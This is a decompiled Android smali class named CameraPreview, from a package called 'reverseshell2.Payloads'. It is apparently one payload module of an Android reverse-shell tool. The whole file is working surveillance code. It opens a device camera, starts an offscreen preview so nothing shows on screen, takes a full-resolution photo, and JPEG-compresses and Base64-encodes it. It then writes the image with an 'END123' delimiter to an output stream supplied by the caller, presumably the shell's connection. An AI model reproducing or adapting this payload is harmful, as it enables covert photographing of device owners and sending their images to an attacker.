.class public Lcom/example/reverseshell2/Payloads/CameraPreview;
.super Ljava/lang/Object;
.source "CameraPreview.java"


# static fields
.field static TAG:Ljava/lang/String; = "cameraPreviewClass"


# instance fields
.field private camera:Landroid/hardware/Camera;

.field private final context:Landroid/content/Context;

.field private out:Ljava/io/OutputStream;


# direct methods
.method public static synthetic $r8$lambda$UiPsommufNPG4pX2VXXofyyvl0A(Lcom/example/reverseshell2/Payloads/CameraPreview;Ljava/lang/String;)V
    .locals 0

    invoke-direct {p0, p1}, Lcom/example/reverseshell2/Payloads/CameraPreview;->lambda$sendPhoto$1(Ljava/lang/String;)V

    return-void
.end method

.method public static synthetic $r8$lambda$ci2fWui5s0-uxIYW6Lo4QPl6G4w(Lcom/example/reverseshell2/Payloads/CameraPreview;Ljava/lang/String;)V
    .locals 0

    invoke-direct {p0, p1}, Lcom/example/reverseshell2/Payloads/CameraPreview;->lambda$writeError$0(Ljava/lang/String;)V

    return-void
.end method

.method static bridge synthetic -$$Nest$mreleaseCamera(Lcom/example/reverseshell2/Payloads/CameraPreview;)V
    .locals 0

    invoke-direct {p0}, Lcom/example/reverseshell2/Payloads/CameraPreview;->releaseCamera()V

    return-void
.end method

.method static bridge synthetic -$$Nest$msendPhoto(Lcom/example/reverseshell2/Payloads/CameraPreview;[B)V
    .locals 0

    invoke-direct {p0, p1}, Lcom/example/reverseshell2/Payloads/CameraPreview;->sendPhoto([B)V

    return-void
.end method

.method static constructor <clinit>()V
    .locals 0

    return-void
.end method

.method public constructor <init>(Landroid/content/Context;)V
    .locals 0

    .line 22
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    .line 23
    iput-object p1, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->context:Landroid/content/Context;

    return-void
.end method

.method private synthetic lambda$sendPhoto$1(Ljava/lang/String;)V
    .locals 2

    .line 85
    const-string v0, "UTF-8"

    :try_start_0
    iget-object v1, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->out:Ljava/io/OutputStream;

    invoke-virtual {p1, v0}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p1

    invoke-virtual {v1, p1}, Ljava/io/OutputStream;->write([B)V

    .line 86
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->out:Ljava/io/OutputStream;

    const-string v1, "END123\n"

    invoke-virtual {v1, v0}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object v0

    invoke-virtual {p1, v0}, Ljava/io/OutputStream;->write([B)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    return-void

    :catch_0
    move-exception p1

    .line 88
    sget-object v0, Lcom/example/reverseshell2/Payloads/CameraPreview;->TAG:Ljava/lang/String;

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    move-result-object p1

    invoke-static {v0, p1}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;)I

    return-void
.end method

.method private synthetic lambda$writeError$0(Ljava/lang/String;)V
    .locals 2

    .line 68
    const-string v0, "UTF-8"

    :try_start_0
    iget-object v1, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->out:Ljava/io/OutputStream;

    invoke-virtual {p1, v0}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p1

    invoke-virtual {v1, p1}, Ljava/io/OutputStream;->write([B)V

    .line 69
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->out:Ljava/io/OutputStream;

    const-string v1, "END123\n"

    invoke-virtual {v1, v0}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object v0

    invoke-virtual {p1, v0}, Ljava/io/OutputStream;->write([B)V
    :try_end_0
    .catch Ljava/io/IOException; {:try_start_0 .. :try_end_0} :catch_0

    return-void

    :catch_0
    move-exception p1

    .line 71
    invoke-virtual {p1}, Ljava/io/IOException;->printStackTrace()V

    return-void
.end method

.method private releaseCamera()V
    .locals 1

    .line 94
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->camera:Landroid/hardware/Camera;

    if-eqz v0, :cond_0

    .line 96
    :try_start_0
    invoke-virtual {v0}, Landroid/hardware/Camera;->stopPreview()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 99
    :catch_0
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->camera:Landroid/hardware/Camera;

    invoke-virtual {v0}, Landroid/hardware/Camera;->release()V

    const/4 v0, 0x0

    .line 100
    iput-object v0, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->camera:Landroid/hardware/Camera;

    :cond_0
    return-void
.end method

.method private sendPhoto([B)V
    .locals 4

    .line 77
    new-instance v0, Ljava/io/ByteArrayOutputStream;

    invoke-direct {v0}, Ljava/io/ByteArrayOutputStream;-><init>()V

    .line 78
    array-length v1, p1

    const/4 v2, 0x0

    invoke-static {p1, v2, v1}, Landroid/graphics/BitmapFactory;->decodeByteArray([BII)Landroid/graphics/Bitmap;

    move-result-object p1

    if-eqz p1, :cond_0

    .line 80
    sget-object v1, Landroid/graphics/Bitmap$CompressFormat;->JPEG:Landroid/graphics/Bitmap$CompressFormat;

    const/16 v3, 0x50

    invoke-virtual {p1, v1, v3, v0}, Landroid/graphics/Bitmap;->compress(Landroid/graphics/Bitmap$CompressFormat;ILjava/io/OutputStream;)Z

    .line 82
    :cond_0
    invoke-virtual {v0}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object p1

    invoke-static {p1, v2}, Landroid/util/Base64;->encodeToString([BI)Ljava/lang/String;

    move-result-object p1

    .line 83
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/example/reverseshell2/Payloads/CameraPreview$$ExternalSyntheticLambda0;

    invoke-direct {v1, p0, p1}, Lcom/example/reverseshell2/Payloads/CameraPreview$$ExternalSyntheticLambda0;-><init>(Lcom/example/reverseshell2/Payloads/CameraPreview;Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 90
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    return-void
.end method

.method private writeError(Ljava/lang/String;)V
    .locals 2

    .line 66
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/example/reverseshell2/Payloads/CameraPreview$$ExternalSyntheticLambda1;

    invoke-direct {v1, p0, p1}, Lcom/example/reverseshell2/Payloads/CameraPreview$$ExternalSyntheticLambda1;-><init>(Lcom/example/reverseshell2/Payloads/CameraPreview;Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 73
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    return-void
.end method


# virtual methods
.method public startUp(ILjava/io/OutputStream;)V
    .locals 5

    .line 28
    const-string v0, "\n"

    const-string v1, "Unable to open camera "

    iput-object p2, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->out:Ljava/io/OutputStream;

    .line 30
    :try_start_0
    invoke-static {p1}, Landroid/hardware/Camera;->open(I)Landroid/hardware/Camera;

    move-result-object p2

    iput-object p2, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->camera:Landroid/hardware/Camera;
    :try_end_0
    .catch Ljava/lang/RuntimeException; {:try_start_0 .. :try_end_0} :catch_1

    if-nez p2, :cond_0

    .line 37
    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-direct {p0, p1}, Lcom/example/reverseshell2/Payloads/CameraPreview;->writeError(Ljava/lang/String;)V

    return-void

    .line 41
    :cond_0
    :try_start_1
    invoke-virtual {p2}, Landroid/hardware/Camera;->getParameters()Landroid/hardware/Camera$Parameters;

    move-result-object p1

    .line 42
    invoke-virtual {p1}, Landroid/hardware/Camera$Parameters;->getSupportedPictureSizes()Ljava/util/List;

    move-result-object p2

    const/4 v0, 0x0

    .line 43
    invoke-interface {p2, v0}, Ljava/util/List;->get(I)Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Landroid/hardware/Camera$Size;

    move v2, v0

    .line 44
    :goto_0
    invoke-interface {p2}, Ljava/util/List;->size()I

    move-result v3

    if-ge v2, v3, :cond_2

    .line 45
    invoke-interface {p2, v2}, Ljava/util/List;->get(I)Ljava/lang/Object;

    move-result-object v3

    check-cast v3, Landroid/hardware/Camera$Size;

    iget v3, v3, Landroid/hardware/Camera$Size;->width:I

    iget v4, v1, Landroid/hardware/Camera$Size;->width:I

    if-le v3, v4, :cond_1

    .line 46
    invoke-interface {p2, v2}, Ljava/util/List;->get(I)Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Landroid/hardware/Camera$Size;

    :cond_1
    add-int/lit8 v2, v2, 0x1

    goto :goto_0

    .line 49
    :cond_2
    iget p2, v1, Landroid/hardware/Camera$Size;->width:I

    iget v1, v1, Landroid/hardware/Camera$Size;->height:I

    invoke-virtual {p1, p2, v1}, Landroid/hardware/Camera$Parameters;->setPictureSize(II)V

    .line 50
    iget-object p2, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->camera:Landroid/hardware/Camera;

    invoke-virtual {p2, p1}, Landroid/hardware/Camera;->setParameters(Landroid/hardware/Camera$Parameters;)V

    .line 51
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->camera:Landroid/hardware/Camera;

    new-instance p2, Landroid/graphics/SurfaceTexture;

    invoke-direct {p2, v0}, Landroid/graphics/SurfaceTexture;-><init>(I)V

    invoke-virtual {p1, p2}, Landroid/hardware/Camera;->setPreviewTexture(Landroid/graphics/SurfaceTexture;)V

    .line 52
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->camera:Landroid/hardware/Camera;

    invoke-virtual {p1}, Landroid/hardware/Camera;->startPreview()V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    goto :goto_1

    :catch_0
    move-exception p1

    .line 54
    invoke-virtual {p1}, Ljava/lang/Exception;->printStackTrace()V

    .line 56
    :goto_1
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/CameraPreview;->camera:Landroid/hardware/Camera;

    new-instance p2, Lcom/example/reverseshell2/Payloads/CameraPreview$1;

    invoke-direct {p2, p0}, Lcom/example/reverseshell2/Payloads/CameraPreview$1;-><init>(Lcom/example/reverseshell2/Payloads/CameraPreview;)V

    const/4 v0, 0x0

    invoke-virtual {p1, v0, v0, p2}, Landroid/hardware/Camera;->takePicture(Landroid/hardware/Camera$ShutterCallback;Landroid/hardware/Camera$PictureCallback;Landroid/hardware/Camera$PictureCallback;)V

    return-void

    :catch_1
    move-exception p2

    .line 32
    invoke-virtual {p2}, Ljava/lang/RuntimeException;->printStackTrace()V

    .line 33
    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-direct {p0, p1}, Lcom/example/reverseshell2/Payloads/CameraPreview;->writeError(Ljava/lang/String;)V

    return-void
.end method
